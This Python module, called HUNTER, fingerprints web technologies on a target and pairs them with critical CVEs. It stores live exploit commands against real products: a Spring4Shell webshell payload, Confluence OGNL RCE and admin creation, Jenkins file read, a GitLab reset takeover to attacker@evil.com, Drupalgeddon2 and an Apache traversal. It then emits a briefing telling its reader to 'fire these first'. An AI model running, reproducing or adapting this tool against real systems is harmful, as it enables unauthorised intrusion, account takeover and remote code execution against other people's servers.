"""
HUNTER — Tech-stack fingerprint + CVE matcher + ready-to-fire exploit lookup.

Detects framework / CMS / dev-tool versions from headers + body + paths,
matches them to known CVE patterns with high-impact public exploits.
"""

from __future__ import annotations

import json
import re
import urllib.parse
import urllib.request
from typing import Any

import requests
requests.packages.urllib3.disable_warnings()

from core.logger import c, log


_TIMEOUT = 12
_UA = "Mozilla/5.0 (HUNTER fingerprinter)"


# ── Detection signatures ──────────────────────────────────────────────────────
# Each: (name, [patterns], [version-extractors])
SIGNATURES: list[dict] = [
    {
        "name": "WordPress",
        "header_patterns": [r"X-Powered-By:\s*WordPress"],
        "body_patterns":   [r'<meta name="generator" content="WordPress (\d+\.\d+(?:\.\d+)?)',
                            r'wp-content/', r'wp-includes/'],
        "paths":           ["/wp-login.php", "/wp-admin/", "/readme.html"],
        "version_extract": [r'WordPress (\d+\.\d+(?:\.\d+)?)'],
    },
    {
        "name": "Drupal",
        "header_patterns": [r"X-Generator:\s*Drupal"],
        "body_patterns":   [r"Drupal\.settings", r'name="generator" content="Drupal'],
        "paths":           ["/CHANGELOG.txt", "/core/CHANGELOG.txt"],
        "version_extract": [r'Drupal[/ ](\d+(?:\.\d+)?)'],
    },
    {
        "name": "Joomla",
        "header_patterns": [],
        "body_patterns":   [r'name="generator" content="Joomla'],
        "paths":           ["/administrator/", "/templates/system/"],
        "version_extract": [r'Joomla[!\- ](\d+\.\d+(?:\.\d+)?)'],
    },
    {
        "name": "GitLab",
        "header_patterns": [r"Server:\s*GitLab", r"X-Gitlab-"],
        "body_patterns":   [r'data-page="dashboard:projects', "GitLab Community", "GitLab Enterprise"],
        "paths":           ["/-/manifest.json", "/help"],
        "version_extract": [r"gitlab[/-](?:v)?(\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "Jenkins",
        "header_patterns": [r"X-Jenkins:\s*(\d+\.\d+(?:\.\d+)?)"],
        "body_patterns":   ["Jenkins", "/jenkins/"],
        "paths":           ["/login", "/manage", "/script", "/asynchPeople/"],
        "version_extract": [r"X-Jenkins:\s*(\d+\.\d+(?:\.\d+)?)", r"Jenkins ver\. (\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "Confluence",
        "header_patterns": [r"X-Confluence-Request-Time"],
        "body_patterns":   ["Atlassian Confluence", "confluence.web."],
        "paths":           ["/dashboard.action", "/login.action"],
        "version_extract": [r"Atlassian Confluence (\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "Jira",
        "header_patterns": [r"X-AREQUESTID", r"X-ASEN"],
        "body_patterns":   ["Atlassian Jira", "jira.webresources"],
        "paths":           ["/secure/Dashboard.jspa", "/login.jsp"],
        "version_extract": [r"Atlassian Jira[^<]*?(\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "Spring",
        "header_patterns": [r"X-Application-Context"],
        "body_patterns":   ["Whitelabel Error Page", "spring-framework"],
        "paths":           ["/actuator", "/actuator/env", "/actuator/heapdump"],
        "version_extract": [r"Spring Framework (\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "Laravel",
        "header_patterns": [r"X-Powered-By:\s*PHP", r"laravel_session"],
        "body_patterns":   ["Whoops, looks like something went wrong", "Laravel"],
        "paths":           ["/.env", "/storage/logs/laravel.log"],
        "version_extract": [r"Laravel (\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "Rails",
        "header_patterns": [r"X-Powered-By:\s*Phusion", r"x-rack-cache"],
        "body_patterns":   ["data-turbolinks", "csrf-param"],
        "paths":           ["/rails/info/properties", "/rails/info/routes"],
        "version_extract": [r"Rails (\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "Django",
        "header_patterns": [],
        "body_patterns":   ["csrfmiddlewaretoken", "Django administration"],
        "paths":           ["/admin/", "/django-admin/"],
        "version_extract": [r"Django/(\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "Express",
        "header_patterns": [r"X-Powered-By:\s*Express"],
        "body_patterns":   [],
        "paths":           [],
        "version_extract": [],
    },
    {
        "name": "Tomcat",
        "header_patterns": [r"Server:\s*Apache-Coyote", r"Server:\s*Tomcat"],
        "body_patterns":   ["Apache Tomcat", "tomcatErrorPage"],
        "paths":           ["/manager/", "/manager/html", "/host-manager/"],
        "version_extract": [r"Apache Tomcat/(\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "WebLogic",
        "header_patterns": [r"X-Powered-By:\s*Servlet", r"Server:\s*WebLogic"],
        "body_patterns":   ["WebLogic Server"],
        "paths":           ["/console/login/LoginForm.jsp", "/_async/AsyncResponseService"],
        "version_extract": [r"WebLogic Server (\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "Magento",
        "header_patterns": [r"X-Magento-Cache-"],
        "body_patterns":   ["Mage.Cookies.path", "Magento_"],
        "paths":           ["/admin/", "/downloader/", "/RELEASE_NOTES.txt"],
        "version_extract": [r"Magento[/ ](\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "Wix",
        "header_patterns": [r"X-Wix-Request-Id"],
        "body_patterns":   ["wix.com", "wixstatic"],
        "paths":           [],
        "version_extract": [],
    },
    {
        "name": "Shopify",
        "header_patterns": [r"X-Shopify-", r"X-ShopId"],
        "body_patterns":   ["Shopify.theme", "shopify.com"],
        "paths":           ["/admin", "/products.json"],
        "version_extract": [],
    },
    {
        "name": "Cloudflare",
        "header_patterns": [r"Server:\s*cloudflare", r"CF-Ray:"],
        "body_patterns":   [],
        "paths":           [],
        "version_extract": [],
    },
    {
        "name": "Nginx",
        "header_patterns": [r"Server:\s*nginx/(\d+\.\d+(?:\.\d+)?)"],
        "body_patterns":   [],
        "paths":           [],
        "version_extract": [r"nginx/(\d+\.\d+(?:\.\d+)?)"],
    },
    {
        "name": "Apache",
        "header_patterns": [r"Server:\s*Apache/(\d+\.\d+(?:\.\d+)?)"],
        "body_patterns":   [],
        "paths":           [],
        "version_extract": [r"Apache/(\d+\.\d+(?:\.\d+)?)"],
    },
]


# ── Known high-impact CVEs with public exploits ──────────────────────────────
# Each: (tech_name, version_match_pattern, cve, severity, exploit_template_or_command)
HIGH_IMPACT_CVES: list[dict] = [
    {"tech":"Spring", "version_max":"5.3.18", "cve":"CVE-2022-22965",
     "name":"Spring4Shell — RCE",
     "severity":"CRITICAL",
     "exploit":'curl "{TARGET}/?class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while((a%3Din.read(b))!%3D-1)%7B%20out.println(new%20String(b))%3B%20%7D%20%7D%20%25%7Bsuffix%7Di"'},
    {"tech":"Confluence", "version_max":"7.18.0", "cve":"CVE-2022-26134",
     "name":"Confluence OGNL injection RCE",
     "severity":"CRITICAL",
     "exploit":'curl "{TARGET}/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29.getInputStream%28%29%2C%22utf-8%22%29%29.%28%40com.opensymphony.webwork.ServletActionContext%40getResponse%28%29.setHeader%28%22X-Cmd-Response%22%2C%23a%29%29%7D/"'},
    {"tech":"Atlassian", "version_max":"any", "cve":"CVE-2023-22515",
     "name":"Confluence broken access control — admin creation",
     "severity":"CRITICAL",
     "exploit":'curl -X POST "{TARGET}/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false" --data "username=admin&fullName=admin&email=a@a.a&password=admin"'},
    {"tech":"Jenkins", "version_max":"2.441", "cve":"CVE-2024-23897",
     "name":"Jenkins arbitrary file read via CLI",
     "severity":"CRITICAL",
     "exploit":'java -jar jenkins-cli.jar -s {TARGET} connect-node "@/etc/passwd"'},
    {"tech":"GitLab", "version_max":"16.6", "cve":"CVE-2023-7028",
     "name":"GitLab account takeover via email reset",
     "severity":"CRITICAL",
     "exploit":'curl -X POST "{TARGET}/users/password" -d "user[email][]=victim@target.com&user[email][]=attacker@evil.com"'},
    {"tech":"Tomcat", "version_max":"9.0.83", "cve":"CVE-2024-50379",
     "name":"Tomcat RCE via JSP upload (race)",
     "severity":"CRITICAL",
     "exploit":"Race upload of .jsp + .Jsp during deploy — see ExploitDB"},
    {"tech":"WordPress", "version_max":"any", "cve":"CVE-2024-25600",
     "name":"WP Bricks Builder unauthenticated RCE",
     "severity":"CRITICAL",
     "exploit":'curl -X POST "{TARGET}/wp-json/bricks/v1/render_element" -H "Content-Type: application/json" -d \'{"postId":1,"element":{"name":"php-code","settings":{"phpCode":"system(\\"id\\")"}}}\''},
    {"tech":"WebLogic", "version_max":"any", "cve":"CVE-2023-21839",
     "name":"WebLogic IIOP/T3 deserialization RCE",
     "severity":"CRITICAL",
     "exploit":"ysoserial CommonsCollections6 → IIOP — see weblogic_iiop_dload"},
    {"tech":"Magento", "version_max":"2.4.6", "cve":"CVE-2024-20720",
     "name":"Magento Adobe Commerce CosmicSting XXE+RCE",
     "severity":"CRITICAL",
     "exploit":'curl "{TARGET}/rest/V1/customers/me" -H "Authorization: Bearer ..." with crafted JSON XXE'},
    {"tech":"Apache", "version_max":"2.4.49", "cve":"CVE-2021-41773",
     "name":"Apache HTTP path traversal + RCE",
     "severity":"CRITICAL",
     "exploit":'curl "{TARGET}/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"'},
    {"tech":"Drupal", "version_max":"10.1", "cve":"CVE-2018-7600",
     "name":"Drupalgeddon2 form RCE",
     "severity":"CRITICAL",
     "exploit":'curl "{TARGET}/?q=user/password&name[%23post_render][]=passthru&name[%23type]=markup&name[%23markup]=id"'},
]


def _http(url: str, timeout: int = _TIMEOUT) -> tuple[str, dict, int]:
    try:
        r = requests.get(url, headers={"User-Agent": _UA},
                         timeout=timeout, verify=False, allow_redirects=True)
        return r.text, dict(r.headers), r.status_code
    except Exception:
        return "", {}, 0


def detect_tech(target_url: str) -> list[dict]:
    """Run header + body + path detection against a URL."""
    detected: list[dict] = []
    body, headers, status = _http(target_url)
    if status == 0:
        return []

    header_blob = "\n".join(f"{k}: {v}" for k, v in headers.items())

    for sig in SIGNATURES:
        hits = []
        version = None
        for pat in sig.get("header_patterns", []):
            m = re.search(pat, header_blob, re.I)
            if m:
                hits.append(("header", pat))
                if m.groups():
                    version = m.group(1)
        for pat in sig.get("body_patterns", []):
            if re.search(pat, body, re.I):
                hits.append(("body", pat))
        # version extractor
        if not version:
            for pat in sig.get("version_extract", []):
                m = re.search(pat, body + "\n" + header_blob, re.I)
                if m:
                    version = m.group(1)
        # path probes
        for path in sig.get("paths", []):
            try:
                pb, ph, ps = _http(target_url.rstrip("/") + path, timeout=8)
                if ps in (200, 401, 403) and len(pb) > 100:
                    hits.append(("path", path))
                    if not version:
                        for pat in sig.get("version_extract", []):
                            m = re.search(pat, pb, re.I)
                            if m:
                                version = m.group(1); break
                    break  # one path hit is enough
            except Exception:
                pass

        if hits:
            detected.append({
                "name":    sig["name"],
                "version": version,
                "evidence": hits[:3],
            })
    return detected


def _version_lte(a: str, b: str) -> bool:
    """a <= b (best-effort dotted-version compare)."""
    try:
        ap = [int(x) for x in re.findall(r"\d+", a)]
        bp = [int(x) for x in re.findall(r"\d+", b)]
        return ap <= bp
    except Exception:
        return False


def match_cves(detected: list[dict]) -> list[dict]:
    """Match detected tech to known high-impact CVEs."""
    out = []
    for tech in detected:
        for cve in HIGH_IMPACT_CVES:
            if cve["tech"].lower() != tech["name"].lower():
                continue
            v = tech.get("version") or ""
            vmax = cve.get("version_max", "")
            if vmax in ("any", ""):
                applicable = True
            elif v:
                applicable = _version_lte(v, vmax)
            else:
                applicable = True  # no version — flag for inspection
            if applicable:
                out.append({**cve, "detected_version": v or "unknown",
                                   "detected_evidence": tech.get("evidence", [])})
    return out


def fingerprint_target(target_url: str) -> dict:
    detected = detect_tech(target_url)
    cves = match_cves(detected)
    log(c(f"fingerprint: detected={len(detected)} tech, applicable_cves={len(cves)}",
          "green" if cves else "cyan"), level="ok")
    return {"target": target_url, "tech": detected, "cves": cves}


def build_briefing_section(result: dict) -> str:
    if not result or (not result.get("tech") and not result.get("cves")):
        return ""
    parts = ["## TECH FINGERPRINT + CVE MATCH"]
    if result.get("tech"):
        parts.append("Detected:")
        for t in result["tech"]:
            v = t.get("version") or "unknown"
            parts.append(f"  - {t['name']} {v}")
    if result.get("cves"):
        parts.append("\n### APPLICABLE CVEs (PUBLIC EXPLOITS — fire these first):")
        for cve in result["cves"]:
            parts.append(f"  - **{cve['cve']} — {cve['name']} ({cve['severity']})**")
            parts.append(f"    Stack: {cve['tech']} <= {cve.get('version_max','any')} | "
                         f"detected: {cve.get('detected_version','unknown')}")
            parts.append(f"    Exploit: `{cve['exploit'][:300]}`")
    return "\n".join(parts)
